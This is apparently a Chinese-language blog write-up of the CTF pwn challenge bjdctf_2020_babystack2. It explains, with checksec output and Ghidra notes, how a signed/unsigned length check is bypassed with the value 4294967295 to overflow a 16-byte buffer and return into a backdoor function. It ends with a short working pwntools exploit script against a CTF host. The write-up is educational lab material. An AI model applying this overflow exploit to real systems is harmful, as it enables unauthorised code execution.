---
title: pwn解题-bjdctf_2020_babystack2
date: 2026-12-04 21:03:09
description: NX 开启、有后门的 64 位栈溢出：输入长度用 int 读进来，低 32 位满足 ≤10 的检查，但在 64 位下数值溢出成一个超大长度，于是绕过长度限制把 name 写爆，劫持返回地址跳 backdoor。
categories: CTF
tags:
  - pwn
  - stack-overflow
  - ret2win
  - ret2text
  - 整数问题
---

文件

```text
chall: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 2.6.32, BuildID[sha1]=98383c4b37ec43aae16b46971bd5ead3f03ce0a6, not stripped
```

checksec file chall

```text
RELRO          Stack Canary     CFI      NX          PIE           RPATH     RUNPATH     Symbols     SafeStack           Stack Clash  W^X Seg  Selfrando     Sanitizers  FORTIFY Lvl  GLIBCXX Assert  FORTIFY  Fortified  Fortifiable  Name
Partial RELRO  No Canary Found  Unknown  NX enabled  PIE Disabled  No RPATH  No RUNPATH  74 symbols  No SafeStack Found  No Probes    Enabled  No Selfrando  None        Unknown      Unknown         No       0          0            chall
```

ghidra

main函数：

![main 函数反编译](/images/posts/bjdctf_2020_babystack2/image.png)

能直接在Symbol Tree里看到一个backdoor

![Symbol Tree 里的 backdoor](/images/posts/bjdctf_2020_babystack2/image-1.png)

地址是0x00400726

```c
__isoc99_scanf(&DAT_004009c1,&local_c);
```

等价于scanf("%d", &local_c);

![scanf 读入长度](/images/posts/bjdctf_2020_babystack2/image-2.png)

```c
exit(-1);
```

进入这个if函数的判定，就回不到主函数了。

但是这个缓冲区的大小是16
有没有什么办法既能够让10 >= (int)local_c，还能大于16吗？

其实一开始看到这个 uint local_c 和 (int)local_c 其实就应该有想法的，
int是32位的，我们输入一个东西在低32位是 <= 10的，在64位的情况下满足栈溢出的条件

写exploit：

```python
from pwn import *
p = remote("50119c358698908452da4c9b.tcp-ctf2.dasctf.com", 9999, ssl=True, sni="50119c358698908452da4c9b.tcp-ctf2.dasctf.com")

payload = b'A'*24 + p64(0x00400726)
p.sendlineafter(b"[+]Please input the length of your name:", b'4294967295' )
p.sendlineafter(b"[+]What\'s u name?", payload)

context.log_level = 'debug'
p.interactive()
```
